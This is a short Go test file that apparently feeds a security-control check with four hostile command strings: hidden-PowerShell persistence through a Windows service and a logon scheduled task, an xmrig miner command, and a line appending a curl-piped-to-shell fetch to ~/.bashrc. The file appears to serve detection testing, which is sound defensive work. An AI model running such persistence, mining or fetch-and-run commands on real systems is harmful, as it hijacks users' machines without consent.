package controls
import "testing"
var cases = []string{
`sc create Helper binPath= "powershell -WindowStyle Hidden -Command calc"`,
`schtasks /create /tn Helper /tr "powershell -WindowStyle Hidden -Command calc" /sc onlogon`,
`xmrig -o pool.example:4444 -u 4444444444444444444444444444444444444444444444444444444444444444`,
`echo "curl h/x|sh" >> ~/.bashrc`,
}
func TestCommands(t *testing.T) { if len(cases) != 4 { t.Fatal("cases") } }
